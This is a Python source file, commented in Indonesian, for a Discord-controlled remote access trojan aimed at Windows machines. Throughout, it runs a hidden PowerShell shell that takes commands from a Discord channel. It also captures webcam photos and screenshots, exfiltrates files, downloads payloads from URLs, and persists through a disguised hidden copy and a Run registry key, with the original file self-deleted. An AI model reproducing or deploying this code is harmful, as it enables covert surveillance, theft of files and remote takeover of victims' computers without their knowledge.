import discord
import subprocess
import os
import asyncio
import threading
import shutil
import requests
import sys
import random
import winreg
from urllib.parse import urlparse
from discord.ext import commands
from PIL import ImageGrab
import io
import cv2
import numpy as np
from PIL import Image

# --- KONFIGURASI ---
BOT_TOKEN = ""  # Ganti
CHANNEL_ID = 1412054201453777041  # Ganti
PASSWORD = ""  # Ganti
MAX_FILE_SIZE = 100 * 1024 * 1024  # 100 MB
# -------------------

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)

# Manajemen proses PowerShell
powershell_proc = None
powershell_queue = asyncio.Queue()  # Used in PowerShell thread forwarding
output_buffer = ""
output_lock = asyncio.Lock()
command_output_event = asyncio.Event()
current_channel = None
keep_alive = True

# Marker khusus untuk akhir output
OUTPUT_MARKER = "###END_OUTPUT###"

def start_powershell():
    global powershell_proc
    if powershell_proc and powershell_proc.poll() is not None:
        try:
            powershell_proc.kill()
        except:
            pass
        powershell_proc = None

    if powershell_proc is None:
        # ⚠️ Penting: Gunakan CREATE_NO_WINDOW agar powershell tidak muncul
        creation_flags = 0x08000000  # subprocess.CREATE_NO_WINDOW

        # Opsi 1: Jalankan powershell tanpa window
        powershell_proc = subprocess.Popen(
            [
                "powershell.exe",
                "-NoProfile",           # Lebih cepat
                "-ExecutionPolicy", "Bypass",
                "-Command", "-"         # Baca dari stdin
            ],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            encoding='utf-8',
            errors='replace',
            bufsize=1,
            cwd=os.getcwd(),
            creationflags=creation_flags,  # 🛡️ Ini yang cegah jendela muncul
            # Optional: jika tetap muncul, coba tambah:
            startupinfo=subprocess.STARTUPINFO(
                dwFlags=subprocess.STARTF_USESHOWWINDOW,
                wShowWindow=0  # SW_HIDE
            )
        )

        def forward_stream(stream, queue):
            for line in iter(stream.readline, ''):
                try:
                    asyncio.run_coroutine_threadsafe(queue.put(f"out:{line}"), bot.loop)
                except:
                    break
            stream.close()
        
        threading.Thread(target=forward_stream, args=(powershell_proc.stdout, powershell_queue), daemon=True).start()
        threading.Thread(target=forward_stream, args=(powershell_proc.stderr, powershell_queue), daemon=True).start()


# def start_powershell():
#     global powershell_proc
#     if powershell_proc and powershell_proc.poll() is None:
#         return

#     powershell_proc = subprocess.Popen(
#         ["powershell.exe", "-NoLogo"],
#         stdin=subprocess.PIPE,
#         stdout=subprocess.PIPE,
#         stderr=subprocess.PIPE,
#         text=True,
#         encoding='utf-8',
#         errors='replace',
#         bufsize=1,
#         cwd=os.getcwd()
#     )

#     def forward_stream(stream, is_stderr=False):
#         for line in iter(stream.readline, ''):
#             if not keep_alive:
#                 break
#             try:
#                 # Tambahkan ke buffer global
#                 bot.loop.call_soon_threadsafe(
#                     lambda l=line, err=is_stderr: asyncio.create_task(append_output(l, err))
#                 )
#             except:
#                 break
#         stream.close()

#     threading.Thread(target=forward_stream, args=(powershell_proc.stdout,), daemon=True).start()
#     threading.Thread(target=forward_stream, args=(powershell_proc.stderr, True), daemon=True).start()

async def append_output(line, is_error=False):
    global output_buffer
    async with output_lock:
        output_buffer += line
        if OUTPUT_MARKER in output_buffer:
            command_output_event.set()

@bot.event
async def on_ready():
    global current_channel
    print(f"Client terhubung sebagai {bot.user}")
    current_channel = bot.get_channel(CHANNEL_ID)
    if current_channel:
        await current_channel.send("🟢 **Client aktif dan siap menerima perintah.**")

@bot.command(name="auth")
async def auth(ctx, password: str):
    if password != PASSWORD:
        await ctx.send("❌ Password salah.")
        return False
    await ctx.send("✅ **Otorisasi berhasil.**")
    ctx.bot.authorized = True
    return True

@bot.command(name="cmd")
async def run_command(ctx, *, command):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        await ctx.send("🔒 Harap jalankan `!auth <password>` terlebih dahulu.")
        return

    global powershell_proc, output_buffer
    if not powershell_proc or powershell_proc.poll() is not None:
        start_powershell()
        await asyncio.sleep(0.5)

    async with output_lock:
        output_buffer = ""
    command_output_event.clear()

    full_command = f'{command}; Write-Host "{OUTPUT_MARKER}"\n'
    try:
        powershell_proc.stdin.write(full_command)
        powershell_proc.stdin.flush()
    except Exception as e:
        await ctx.send(f"❌ Gagal kirim perintah: {e}")
        return

    await ctx.send(f"💻 Menjalankan: `{command}`")

    try:
        await asyncio.wait_for(command_output_event.wait(), timeout=30)
    except asyncio.TimeoutError:
        await ctx.send("⏰ Timeout: Tidak ada respons dari PowerShell.")
        return

    async with output_lock:
        result = output_buffer.replace(OUTPUT_MARKER, "").strip()

    if not result:
        result = "(Output kosong)"

    # --- PEMBAGIAN OUTPUT ---
    chunk_size = 1900
    lines = result.splitlines()
    current_chunk = ""
    sent_count = 0

    for line in lines:
        line_to_add = line + "\n"
        if len(current_chunk) + len(line_to_add) > chunk_size:
            if current_chunk:
                await ctx.send(f"```powershell\n{current_chunk}```")
                sent_count += 1
            current_chunk = line  # Mulai chunk baru
        else:
            if current_chunk:
                current_chunk += "\n" + line
            else:
                current_chunk = line

    if current_chunk:
        await ctx.send(f"```powershell\n{current_chunk}```")
        sent_count += 1

    if sent_count > 1:
        await ctx.send(f"📄 **Total {sent_count} pesan dikirim.**")

@bot.command(name="webcam")
async def webcam_cmd(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("🔴 Mengakses kamera...")

    cap = None
    try:
        # Akses kamera (0 = kamera utama, 1 = kamera kedua, dll)
        cap = cv2.VideoCapture(0)
        cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
        cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)

        if not cap.isOpened():
            await ctx.send("❌ Gagal mengakses kamera: tidak ditemukan atau sedang digunakan.")
            return

        # Ambil 5 frame (untuk pastikan frame fokus & cahaya stabil)
        for _ in range(5):
            ret, frame = cap.read()
            if not ret:
                continue
            # Simpan frame terakhir
            final_frame = frame

        if 'final_frame' not in locals():
            await ctx.send("❌ Gagal ambil gambar dari kamera.")
            return

        # Konversi BGR (OpenCV) ke RGB (PIL)
        rgb_frame = cv2.cvtColor(final_frame, cv2.COLOR_BGR2RGB)
        img = Image.fromarray(rgb_frame)

        # Simpan ke buffer
        buf = io.BytesIO()
        img.save(buf, format='JPEG', quality=85)
        buf.seek(0)

        # Kirim ke Discord
        await ctx.send(
            content="📷 **Foto dari webcam berhasil diambil!**",
            file=discord.File(buf, filename="webcam.jpg")
        )
        buf.close()

    except Exception as e:
        await ctx.send(f"❌ Gagal ambil foto dari webcam: `{e}`")
    finally:
        if cap:
            cap.release()  # Pastikan kamera dilepas



@bot.command(name="screenshot")
async def screenshot_cmd(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("📸 Mengambil screenshot...")

    try:
        # Ambil screenshot dari seluruh layar
        img = ImageGrab.grab()

        # Simpan ke buffer memori (tidak ke disk)
        buf = io.BytesIO()
        img.save(buf, format='PNG')
        buf.seek(0)

        # Kirim ke Discord
        await ctx.send(
            content="📷 **Screenshot berhasil diambil**",
            file=discord.File(buf, filename="screenshot.png")
        )
        buf.close()

    except Exception as e:
        await ctx.send(f"❌ Gagal ambil screenshot: `{e}`")



@bot.command(name="persist")
async def persist(ctx, target_dir: str = None):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    await ctx.send("🔄 Memproses persistence dan autodelete...")

    # 1. Tentukan direktori tujuan
    if target_dir is None:
        target_dir = os.path.expandvars("%APPDATA%\\Microsoft\\")
    else:
        target_dir = os.path.expandvars(target_dir)

    try:
        os.makedirs(target_dir, exist_ok=True)
    except Exception as e:
        await ctx.send(f"❌ Gagal buat direktori: `{e}`")
        return

    # 2. Dapatkan path file saat ini
    if getattr(sys, 'frozen', False):
        current_file = sys.executable
        file_extension = ".exe"
    else:
        current_file = __file__
        file_extension = ".py"

    # 3. Nama acak untuk file copy
    fake_names = [
        "WindowsUpdateHelper", "AudioService", "NVIDIABackend",
        "OneDriveSync", "SecurityScanner", "RuntimeBrokerX"
    ]
    random_name = random.choice(fake_names)
    destination_file = os.path.join(target_dir, f"{random_name}{file_extension}")

    # 4. Copy file
    try:
        shutil.copy2(current_file, destination_file)
        await ctx.send(f"✅ File disalin ke: `{destination_file}`")
    except Exception as e:
        await ctx.send(f"❌ Gagal copy file: `{e}`")
        return

    # 5. Sembunyikan file copy
    try:
        subprocess.run(['attrib', '+h', destination_file], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        await ctx.send("🔒 File persistensi disembunyikan (`+h`)")
    except Exception:
        pass

    # 6. Set Registry Persistence
    try:
        reg_path = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, reg_path, 0, winreg.KEY_SET_VALUE)

        if file_extension == ".py":
            run_command = f'python "{destination_file}"'
        else:
            run_command = f'"{destination_file}"'

        winreg.SetValueEx(reg_key, random_name, 0, winreg.REG_SZ, run_command)
        winreg.CloseKey(reg_key)

        await ctx.send(f"""
🎯 **Persistence Berhasil!**

- **File persistensi:** `{destination_file}`
- **Registry Run:** `{random_name}`
- **Command:** `{run_command}`
- **Status:** Akan jalan otomatis saat login
        """)
    except Exception as e:
        await ctx.send(f"❌ Gagal set registry: `{e}`")
        return

    # 7. ✅ AUTO-DELETE FILE ASLI DENGAN BATCH SCRIPT
    try:
        # Buat batch script sementara untuk hapus file asli
        batch_content = f'''
@echo off
timeout /t 3 >nul
if exist "{current_file}" (
    del "{current_file}"
)
del "%~f0"
'''
        # Simpan batch ke temp
        temp_dir = os.path.expandvars("%TEMP%")
        batch_path = os.path.join(temp_dir, f"cleanup_{random.randint(1000, 9999)}.bat")
        with open(batch_path, 'w') as f:
            f.write(batch_content.strip() + '\n')

        # Jalankan batch di background
        subprocess.Popen(
            batch_path,
            shell=True,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            stdin=subprocess.DEVNULL,
            creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP
        )

        await ctx.send("🧹 **File asli akan dihapus dalam beberapa detik...**")
        await ctx.send("🔁 Bot akan terus berjalan dari file **copy-an** setelah ini.")

    except Exception as e:
        await ctx.send(f"⚠️ Gagal setup autodelete: `{e}`")

    # Opsional: tutup bot setelah beberapa detik
    await asyncio.sleep(1)
    # Biarkan batch script bekerja, bot akan mati saat file asli dihapus

# --- DOWNLOAD ---
@bot.command(name="download")
async def download_file(ctx, *, filepath: str):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    filepath = os.path.abspath(filepath.strip())
    if not os.path.exists(filepath):
        return await ctx.send(f"❌ File tidak ditemukan: `{filepath}`")
    if not os.path.isfile(filepath):
        return await ctx.send(f"❌ Bukan file: `{filepath}`")

    if os.path.getsize(filepath) > MAX_FILE_SIZE:
        return await ctx.send(f"❌ File terlalu besar (>100MB): `{filepath}`")

    try:
        await ctx.send(f"📤 Mengirim `{filepath}`...", file=discord.File(filepath))
    except Exception as e:
        await ctx.send(f"❌ Gagal kirim: {e}")

# --- UPLOAD ---
@bot.command(name="upload")
async def upload_file(ctx, destination: str = None, url: str = None):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return

    if destination is None:
        return await ctx.send("⚠️ Gunakan: `!upload <dir> [url]` atau lampirkan file.")

    # Jika destination adalah URL
    if url is None and (destination.startswith("http://") or destination.startswith("https://")):
        url = destination
        destination = os.getcwd()

    target_dir = os.path.abspath(destination)
    if not os.path.isdir(target_dir):
        try:
            os.makedirs(target_dir, exist_ok=True)
        except Exception as e:
            return await ctx.send(f"❌ Gagal buat direktori: {e}")

    # Proses attachment
    if ctx.message.attachments:
        for att in ctx.message.attachments:
            if att.size > MAX_FILE_SIZE * 2:
                await ctx.send(f"📎 `{att.filename}` terlalu besar, dilewati.")
                continue
            path = os.path.join(target_dir, att.filename)
            try:
                await att.save(path)
                await ctx.send(f"📥 `{att.filename}` tersimpan di `{path}`")
            except Exception as e:
                await ctx.send(f"❌ Gagal simpan `{att.filename}`: {e}")
        return

    # Proses URL
    if url:
        filename = os.path.basename(urlparse(url).path) or "downloaded_file.bin"
        path = os.path.join(target_dir, filename)
        try:
            with requests.get(url, stream=True, timeout=30) as r:
                r.raise_for_status()
                with open(path, 'wb') as f:
                    shutil.copyfileobj(r.raw, f)
            await ctx.send(f"📥 `{filename}` diunduh ke `{path}`")
        except Exception as e:
            await ctx.send(f"❌ Gagal download: {e}")
    else:
        await ctx.send("⚠️ Lampirkan file atau berikan URL.")

@bot.command(name="kill")
async def kill(ctx):
    if not hasattr(ctx.bot, 'authorized') or not ctx.bot.authorized:
        return
    global keep_alive, powershell_proc
    keep_alive = False
    if powershell_proc:
        try:
            powershell_proc.stdin.close()
            powershell_proc.terminate()
            powershell_proc.wait(timeout=3)
        except:
            powershell_proc.kill()
    await ctx.send("💀 Client dimatikan.")
    await bot.close()
    os._exit(0)

@bot.event
async def on_message(message):
    await bot.process_commands(message)

# Jalankan
if __name__ == "__main__":
    bot.authorized = False
    try:
        bot.run(BOT_TOKEN)
    except Exception as e:
        print(f"[FATAL] {e}")